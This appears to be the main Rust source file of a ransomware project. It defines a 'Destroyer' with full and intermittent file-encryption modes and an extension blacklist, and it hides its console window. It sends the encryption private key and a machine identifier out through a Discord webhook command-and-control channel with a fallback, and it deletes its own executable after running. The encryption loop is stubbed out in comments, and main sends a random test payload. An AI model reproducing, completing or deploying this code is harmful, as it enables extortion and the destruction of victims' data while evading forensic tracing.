// #![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window)

mod c2;
mod pkg;

use crate::c2::c2_manager::{C2, ExfilPayload};
use crate::c2::discord::{DiscordWebhook , DiscordChannel};
use crate::c2::fallback::Fallback;

// use fluxencrypt::{env, keys::private_key};
use rand;
use std::path::{Path, PathBuf};
use zeroize::Zeroize;
// use fluxencrypt::{Config, HybridCipher, env};
// use fluxencrypt::keys::{KeyPair, private_key, public_key};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full,               // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}

struct Destroyer {
    public_key: String,
    black_list_extensions: Vec<String>,
    encrypted_key_path: PathBuf,
}

impl Destroyer {
    fn new(public_key: String, encrypted_key_path: PathBuf) -> Result<Destroyer, String> {
        Ok(Destroyer {
            public_key,
            black_list_extensions: pkg::black_list(),
            encrypted_key_path,
        })
    }

    fn already_effected() -> bool {
        false
    }

    fn self_removing() -> Result<(), String> {
        let current_exe = std::env::current_exe().map_err(|e| format!("Cannot find current executable: {e}"))?;
        std::fs::remove_file(&current_exe).map_err(|e| format!("Cannot remove executable: {e}"))?;
        std::process::exit(1);
    }

    fn should_encrypt(path: &Path, blacklist: &[String]) -> bool {
        let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
            return true; // no extension → treat as data file (optional)
        };
        let ext = format!(".{}", ext.to_lowercase());
        !blacklist.iter().any(|b| b == &ext)
    }

    fn encrypt(&self) -> Result<(), String> {
        // let files = pkg::discover_files();
        // let targets: Vec<_> = files
        //     .into_iter()
        //     .filter(|p| Destroyer::should_encrypt(p, &self.black_list_extensions))
        //     .collect();

        // for path in targets {
        //     // hybrid: generate AES key, encrypt file, wrap AES key with RSA public key
        //     // append wrapped key to file or store in metadata
        // }
        Ok(())
    }



    fn send_to_c2(
        private_key: String,
        machine_identifier: String,
        encryption_key_fingerprint: String,
    ) -> Option<()> {
        let mut payload = ExfilPayload {
            private_key,
            machine_identifier,
            encryption_key_fingerprint,
        };

        let mut c2 = C2::new();
        let mut url = pkg::webhook_url();
        if !url.is_empty() {
            c2 = c2.with(Box::new(DiscordChannel { url: url.clone() }));
        }
        if let Some(path) = pkg::fallback_path() {
            c2 = c2.fallback(Box::new(Fallback { path }));
        }

        let result = c2.send(&payload);

        c2.destroy();
        payload.destroy();
        url.zeroize();

        result
    }

}
fn main() -> Result<(), String> {

    let mut payload = ExfilPayload {
        private_key: pkg::random_hex(32),
        machine_identifier: pkg::random_hex(16),
        encryption_key_fingerprint: pkg::random_hex(20),
    };

    let mut c2 = C2::new();

    // Use the single source of truth for the webhook URL.
    let url = pkg::webhook_url();
    if !url.is_empty() {
        c2 = c2.with(Box::new(DiscordChannel { url }));
    }

    if let Some(path) = pkg::fallback_path() {
        c2 = c2.fallback(Box::new(Fallback { path }));
    }

    let result = c2.send(&payload);

    c2.destroy();
    payload.destroy();

    std::thread::sleep(std::time::Duration::from_secs(5));
    Ok(())
}
